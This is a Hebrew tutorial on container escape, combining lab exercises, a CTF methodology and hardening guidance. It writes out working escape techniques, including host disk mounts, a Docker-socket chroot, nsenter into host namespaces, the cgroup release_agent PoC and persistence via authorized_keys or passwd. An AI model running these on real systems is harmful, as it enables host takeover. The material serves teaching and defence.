# Container Escape

## סקירה

קונטיינר זה בסך הכל תהליך לינוקס רגיל שרואה רק חלק מהמארח (host). הוא **לא** מכונה וירטואלית. **בריחה מקונטיינר** (container escape) זה לצאת מהמגבלות האלה ולהגיע למארח, או למשאבים של קונטיינרים אחרים.

זה קורה בשתי דרכים:

1. **הגדרה שגויה** (הכי נפוץ בפער): הריצו את הקונטיינר עם הגדרות שמורידות או עוקפות את הבידוד שלו. את זה נתרגל כאן.
2. **חולשת תוכנה** (CVE) ב-runtime או בליבה: נדיר ויותר מתקדם.

אז הדבר הראשון שצריך לדעת זה **לבדוק איך הקונטיינר הוגדר**.

---

## 1. מודל הבידוד

| מנגנון | מה הוא מגביל | מה נשבר אם הוא חלש |
|---|---|---|
| **Namespaces** (pid, mnt, net, user, ipc, uts, cgroup) | מה התהליך יכול *לראות* | רואים תהליכים, מערכת קבצים או רשת של המארח |
| **cgroups** | כמה הוא יכול *לצרוך* | מגבלות המשאבים לא עובדות, ואפשר לתקוף דרך מערכת הקבצים של ה-cgroup |
| **Capabilities** | אילו כוחות root יש לו | `CAP_SYS_ADMIN`, `CAP_SYS_PTRACE` ו-`CAP_DAC_READ_SEARCH` זה כמעט root על המארח |
| **seccomp** | אילו קריאות מערכת (syscalls) הוא יכול להריץ | נפתחות קריאות מסוכנות כמו `mount`, `unshare` ו-`keyctl` |
| **AppArmor / SELinux** | מה מותר לגשת אליו בקבצים ובתהליכים | עוקפים את בקרת הגישה |
| **ליבה משותפת** | כלום: כל הקונטיינרים רצים על אותה ליבה | כל באג בליבה יכול להיות בריחה |

רוב הבריחות בעולם האמיתי מגיעות מ**הגדרות שגויות** (מחלקות A עד D למטה). השאר זה CVE-ים בליבה וב-runtime.

---

## 2. מחלקות הבריחה העיקריות

**A. קונטיינרים עם הרשאות מלאות (`--privileged`)**
כל ה-capabilities, בלי seccomp, ועם גישה להתקנים של המארח. מבפנים אפשר לעשות mount לדיסק של המארח (`/dev/sda1`) או לנצל את ה-`release_agent` של ה-cgroup. זה הממצא הכי נפוץ בבדיקות אמיתיות.

**B. Docker socket שמוּנט פנימה (`-v /var/run/docker.sock:/var/run/docker.sock`)**
מי שיש לו את ה-socket הוא root על המארח. מבקשים מה-daemon להריץ קונטיינר חדש עם `/` מוּנט. לא צריך אקספלויט, רק את ה-API.

**C. mounts ו-namespaces מסוכנים**

- volumes מסוג `hostPath` (ב-Kubernetes) שמרכיבים את `/`, `/etc` או `/var/log`
- `--pid=host` חושף את התהליכים של המארח, ועם `ptrace` או `nsenter` אפשר להיכנס אליהם
- `--net=host` חושף שירותים מקומיים של המארח ואת כתובת ה-metadata של הענן
- `/proc/sys`, `/sys` או `core_pattern` שאפשר לכתוב אליהם

**D. capabilities עודפים**

- `CAP_SYS_ADMIN`: mount, תעלולי cgroup
- `CAP_SYS_PTRACE` יחד עם ה-PID namespace של המארח: הזרקה לתהליכים של המארח
- `CAP_DAC_READ_SEARCH`: התקפת "Shocker" משתמשת ב-`open_by_handle_at` כדי לקרוא קבצים של המארח
- `CAP_SYS_MODULE`: טעינת מודול ליבה

**E. חולשות ב-runtime ובליבה (תלוי כמה המערכת מעודכנת)**

- **CVE-2019-5736**: דריסה של הבינארי של runc דרך `/proc/self/exe`
- **CVE-2024-21626** ("Leaky Vessels"): file descriptor שדלף ב-runc ונותן דרך למערכת הקבצים של המארח דרך `WORKDIR`
- **CVE-2022-0847** "Dirty Pipe" ו-**CVE-2022-0185**: באגים בליבה שאפשר להגיע אליהם מתוך קונטיינר
- **CVE-2022-0492**: בריחה דרך `release_agent` של cgroup v1 גם בלי הרשאות מלאות

**F. דרכים ברמת ה-orchestrator (Kubernetes)**
Service account tokens עם יותר מדי הרשאות, ה-API של ה-kubelet חשוף בפורט 10250, ויצירת pod מורשה דרך ניצול של RBAC. לרוב ה"בריחות" האלה בכלל לא נוגעות בליבה.

---

## 3. המעבדה הבטוחה שלכם

ב-Mac, **Docker Desktop מריץ את הקונטיינרים בתוך מכונת לינוקס וירטואלית מוסתרת**. כשאנחנו "בורחים למארח", המארח הוא *המכונה הזאת*, לא macOS ולא הקבצים שלכם. אפשר לשבור דברים בכיף. במקרה הכי גרוע מפעילים את Docker מחדש.

פתחו את Docker Desktop וחכו שסמל הלווייתן יראה "running".

> **עברו על השלבים לפי הסדר.** תריצו כל פקודה בעצמכם, תסתכלו על הפלט, ורק אז תמשיכו לקרוא. שגיאות זה טוב: תקראו אותן.

### שלב 1: להפעיל קונטיינר

```bash
docker run --rm -it alpine:3.20 sh
```

השורה שלכם משתנה למשהו כמו `/ #`. אתם בתוך קונטיינר. תקלידו:

```bash
whoami
```

התשובה היא `root`. זה נשמע מלחיץ, אבל root בתוך הקונטיינר הוא לא root על המארח כל עוד הבידוד מחזיק, ואת הבידוד הזה אנחנו בודקים. תקלידו `exit` כדי לצאת.

### שלב 2: לבדוק את ההתקנים

```bash
docker run --rm -it alpine:3.20 sh
ls /dev
```

`/dev` מראה את התקני החומרה שהקונטיינר רואה. קונטיינר רגיל מקבל רק כמה התקני-דמה בסיסיים.

תראו בערך 15 רשומות לא מזיקות כמו `null`, `random` ו-`tty`. תזכרו כמה הרשימה הזאת קצרה, ואז `exit`.

### שלב 3: מצב privileged

אותה פקודה עם עוד מילה אחת, `--privileged`:

```bash
docker run --rm -it --privileged alpine:3.20 sh
ls /dev
```

הפעם הרשימה ענקית, מאות רשומות. תחפשו את `vda`, `vda1` ו-`vdb` לקראת הסוף. אלה התקני הבלוקים האמיתיים של המארח, ועכשיו רואים אותם מתוך הקונטיינר.

### שלב 4: להשוות את ה"מנעולים"

תריצו את זה בקונטיינר הרגיל ואז בקונטיינר ה-privileged:

```bash
grep -E 'CapEff|Seccomp' /proc/self/status
```

| בדיקה | קונטיינר רגיל | קונטיינר `--privileged` | מה זה אומר |
|---|---|---|---|
| `CapEff` | `00000000a80425fb` | `000001ffffffffff` | מסכת ביטים של capabilities. ב-privileged כל הביטים דלוקים: כוחות root מלאים. |
| `Seccomp` | `2` (פילטר פעיל) | `0` (כבוי) | אין יותר פילטר syscalls, אז `mount` ועוד קריאות מסוכנות פתוחות. |
| `/dev` | ~15 רשומות לא מזיקות | מאות, כולל `vda`, `vda1` | privileged חושף את הדיסקים הגולמיים של המארח. |

קונטיינר חלש נראה אחרת מבפנים, ולבדוק את זה לוקח שניות. התקני בלוקים גולמיים ב-`/dev`, `Seccomp: 0` או `CapEff` מלא: כל אחד מהם אומר שכנראה אפשר לברוח.

### מעבדה A: בריחה מקונטיינר privileged

בתוך קונטיינר `--privileged`:

```bash
mkdir /mnt/host
mount /dev/vda1 /mnt/host
ls /mnt/host
```

מה בדיוק קרה פה:

- `--privileged` הכניס את הדיסק הגולמי של המכונה הווירטואלית (`/dev/vda1`) ל-`/dev` של הקונטיינר.
- הוא גם נתן לכם `CAP_SYS_ADMIN` וכיבה את seccomp, ולכן `mount` עבד.
- עשיתם mount לדיסק של המארח בתוך הקונטיינר, ועכשיו אפשר לקרוא ולכתוב אליו ישר.

ב-Docker Desktop, `/dev/vda1` הוא דיסק ה*נתונים* של המכונה הווירטואלית, אז תראו `docker/` ו-`containerd/` במקום `etc/`. זה עדיין רע מאוד, כי ב-`docker/` יושבים השכבות והנפחים של כל שאר הקונטיינרים. בשרת לינוקס אמיתי, אותו טריק על דיסק השורש נותן לכם את `/etc/shadow` ומפתחות SSH.

ועכשיו החלק החשוב: תריצו את אותן פקודות בקונטיינר **בלי** `--privileged`. ה-`mount` נכשל עם `Operation not permitted`. ככה נראית הגנה שעובדת.

### מעבדה B: בריחה דרך ה-Docker socket

ה-Docker socket הוא הכניסה ל-API של ה-Docker daemon, שרץ כ-root על המארח. מי שיכול לכתוב אליו יכול להגיד ל-daemon להריץ כל קונטיינר, גם כזה שמערכת הקבצים הראשית של המארח מוּנטת בו. ה-daemon לא בודק מי מבקש.

תריצו קונטיינר עם ה-socket מוּנט:

```bash
docker run --rm -it -v /var/run/docker.sock:/var/run/docker.sock alpine:3.20 sh
```

החלק `-v ... docker.sock` הוא הטעות. תוודאו שהוא שם:

```bash
ls -l /var/run/docker.sock
```

אתם אמורים לראות שורה שמתחילה ב-`srw-rw----`. ה-`s` בהתחלה אומר שזה socket. תישארו בפנים, ותבקשו מה-daemon קונטיינר חדש שמרכיב את כל מערכת הקבצים של המארח:

```bash
apk add --no-cache docker-cli
docker run -v /:/host --rm -it alpine chroot /host sh
```

`-v /:/host` מרכיב את כל מערכת הקבצים של המארח, ו-`chroot /host` הופך אותה לשורש שלכם. עכשיו אתם root על ה"מארח" (ב-Mac, מכונת ה-Docker הווירטואלית). לא היה פה שום אקספלויט, רק ה-API.

אין CLI? תדברו עם ה-API ישירות:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/containers/json
```

---

## 4. השיטה ל-CTF

קודם עושים enumeration, ואז בוחרים טכניקה לפי מה שמצאתם. לא זורקים אקספלויטים על עיוור.

### שלב 1: enumeration (בערך 60 שניות)

```bash
id; hostname                          # in a container, the hostname is often a hash
cat /proc/1/cgroup; ls -la /.dockerenv
grep -E 'CapEff|Seccomp' /proc/self/status
capsh --decode=<CapEff value>         # turns the hex into names (needs libcap)
ls /dev | head -50                    # lots of devices means privileged
ls -l /var/run/docker.sock            # is the Docker socket mounted?
mount | grep -vE 'proc|sysfs|cgroup|devpts|mqueue|tmpfs'   # suspicious host mounts
ps aux | wc -l                        # hundreds of processes means the host PID namespace
cat /sys/fs/cgroup/cgroup.controllers 2>/dev/null           # exists means cgroup v2
env; ls /var/run/secrets/kubernetes.io/serviceaccount 2>/dev/null   # Kubernetes?
```

כלים כמו **deepce.sh**, **CDK**, **amicontained** ו-**linpeas** עושים את כל זה לבד. תשתמשו בהם, אבל תדעו מה הם בודקים.

### שלב 2: להתאים את הממצא לטכניקה

**ממצא 1: ה-Docker socket מוּנט** (הניצחון הכי נפוץ ב-CTF)
זה בדיוק מעבדה B למעלה: מבקשים מה-daemon קונטיינר עם `/` מוּנט. הדגל בדרך כלל נמצא ב-`/host/root/flag.txt`.

**ממצא 2: קונטיינר privileged** (`CapEff: 000001ffffffffff`, `Seccomp: 0`)
רואים את הדיסקים של המארח ב-`/dev`, אז עושים להם mount:

```bash
fdisk -l                   # find the host disk, e.g. /dev/sda1, /dev/vda1, /dev/nvme0n1p1
mkdir /mnt/h && mount /dev/sda1 /mnt/h
ls /mnt/h/root             # host's root directory
chroot /mnt/h sh           # now you're on the host's filesystem
```

בשרת אמיתי, עושים mount לדיסק שיש בו את `/etc`, ואז מחפשים את `etc/shadow` או מפתחות SSH ב-`root/.ssh`.

**ממצא 3: ה-PID namespace של המארח יחד עם capability חזק** (`--pid=host`, `CAP_SYS_PTRACE` או `CAP_SYS_ADMIN`)
`ps aux` מראה את `systemd`, `sshd` וכאלה. נכנסים ל-namespaces של PID 1:

```bash
nsenter --target 1 --mount --uts --ipc --net --pid -- sh
```

עכשיו אתם בתוך ה-namespaces של המארח: shell אמיתי על המארח. נקי ומהיר.

**ממצא 4: `CAP_SYS_ADMIN` בלי כל ה-privileged** (תעלול ה-`release_agent` של cgroup v1)
זה ה-PoC הקלאסי של Felix Wilhelm, ושווה להכיר אותו טוב:

```bash
mkdir /tmp/cg && mount -t cgroup -o rdma cgroup /tmp/cg   # or another controller, e.g. memory
mkdir /tmp/cg/x
echo 1 > /tmp/cg/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cg/release_agent
printf '#!/bin/sh\nid > %s/out\n' "$host_path" > /cmd
chmod +x /cmd
sh -c "echo \$\$ > /tmp/cg/x/cgroup.procs"   # the process joins the cgroup and exits
cat /out                                      # the command ran on the host
```

הרעיון: כשה-cgroup מתרוקן, הליבה מריצה את התוכנית `release_agent` **כ-root של המארח**. אז מכוונים אותה לסקריפט שכתבתם. זה עובד רק ב-**cgroup v1**, אז במערכות חדשות עם cgroup v2 (כולל Docker Desktop היום) זה נכשל.

**ממצא 5: mounts או capabilities מסוכנים**

| מה רואים | מה לנסות |
|---|---|
| `/` או `/etc` של המארח מוּנטים עם הרשאת כתיבה | להוסיף מפתח SSH שלכם ל-`/host/root/.ssh/authorized_keys`, או להוסיף משתמש root ל-`/host/etc/passwd` |
| `CAP_DAC_READ_SEARCH` | אקספלויט "Shocker" קורא כל קובץ במארח דרך `open_by_handle_at` |
| `CAP_SYS_MODULE` | לטעון מודול ליבה שפותח reverse shell |
| `/proc/sys/kernel/core_pattern` שאפשר לכתוב אליו | להגדיר אותו ל-`\|/path/to/script`, ואז להקריס תהליך; הליבה מריצה את הסקריפט על המארח |
| יש service account token של Kubernetes | `kubectl --token=... auth can-i --list`; אם אפשר ליצור pods, יוצרים pod מורשה עם `hostPath: /` |

**ממצא 6: שום דבר לא מוגדר לא נכון**
בודקים את גרסאות הליבה וה-runtime (`uname -r`, וגם `runc --version` אם יש) ומשווים ל-CVE-ים מוכרים:

- runc < 1.1.12: **CVE-2024-21626** (Leaky Vessels)
- runc < 1.0-rc6: **CVE-2019-5736**
- ליבה 5.8 עד 5.16: **CVE-2022-0847** (Dirty Pipe)

מחפשים את הגרסה המדויקת ב-Exploit-DB או ב-GitHub. ב-CTF, base image ישן כמו `FROM ubuntu:16.04` זה בדרך כלל רמז שזו הדרך.

### שלב 3: הסיכום

מתחילים ב-enumeration של מה שהקונטיינר באמת יכול לעשות: capabilities, seccomp, mounts ו-namespaces. קונטיינרים חולקים את הליבה של המארח, אז בריחה היא בדרך כלל הגדרה שגויה: דגל privileged, Docker socket שמוּנט, PID namespace של המארח, או capability מיותר כמו SYS_ADMIN. אם כל אלה נעולים, בודקים את גרסאות ה-runtime והליבה מול CVE-ים מוכרים כמו Leaky Vessels או Dirty Pipe. ומצד ההגנה: להוריד את כל ה-capabilities, להריץ כמשתמש לא-root עם user namespaces, להשאיר את פרופילי ברירת המחדל של seccomp ו-AppArmor, אף פעם לא למנט את ה-socket, ולהשתמש ב-gVisor או Kata לעומסי עבודה שלא סומכים עליהם.

---

## 5. הגנה: מה להקשיח

- אל תשתמשו ב-`--privileged`, ואל תמנטו את ה-Docker socket. עדיף **Docker ללא root** (rootless) או **Podman**.
- תורידו הכל ותחזירו רק את מה שצריך: `--cap-drop=ALL`
- תשאירו את פרופיל ברירת המחדל של **seccomp**, ותפעילו **AppArmor** או **SELinux**
- תגדירו `no-new-privileges`, תשתמשו ב**מערכת קבצים ראשית לקריאה בלבד**, ותריצו כ**משתמש לא-root**
- תפעילו **user namespaces**, ככה ש-root בקונטיינר הוא לא root במארח
- ב-Kubernetes: תאכפו **Pod Security Standards (Restricted)**, תחסמו `hostPath`, ותגדירו `automountServiceAccountToken: false`
- תעדכנו את הליבה ואת ה-runtime. לקוד שלא סומכים עליו, תשתמשו ב-**gVisor** או ב-**Kata / Firecracker**, שמבודדים עם ליבה נפרדת
- תזהו אירועים עם **Falco** או **Tetragon**: תחפשו mounts מתוך קונטיינרים, `nsenter`, וכתיבות ל-`release_agent`

**מעבדה C: רואים את ההגנות מנצחות.** תריצו שוב את שתי המעבדות במצב מוקשח:

```bash
docker run --rm -it --cap-drop=ALL --security-opt no-new-privileges --read-only alpine:3.20 sh
```

תנסו את ה-`mount` ממעבדה A ותנסו להגיע למארח. שום דבר לא עובד, וזו בדיוק הנקודה.

---

## 6. איך מתרגלים (בחוקיות)

- ה-VM של Docker Desktop שלכם, עם המעבדות שלמעלה. תריצו קונטיינר `--privileged`, ואז קונטיינר עם ה-socket מוּנט. תברחו מכל אחד, ואז תתקנו.
- **TryHackMe**: החדרים "Docker Rodeo" ו-"Container Vulnerabilities".
- **HackTheBox**: מכונות עם התג "Docker" שיש בהן pivot דרך קונטיינר.
- **Kubernetes Goat** ו-**Bad Pods** של Bishop Fox בשביל Kubernetes.
- החלק על קונטיינרים ב-**HackTricks**, לסיכומים מסודרים.
- תקראו את הניתוחים של CVE-2019-5736 ושל CVE-2024-21626. להבין *למה* הם עבדו מלמד הרבה יותר מלהעתיק payload.

### סדר למידה מומלץ

1. Namespaces ו-cgroups ביד (`unshare`, `nsenter`, `/sys/fs/cgroup`)
2. Capabilities (`capsh`, `man capabilities`)
3. בריחות של הגדרה שגויה (B, A, C למעלה) במעבדה
4. שחזור של CVE על מכונה וירטואלית שהשארתם ישנה בכוונה
5. הקשחה וזיהוי, כדי שתכירו את שני הצדדים
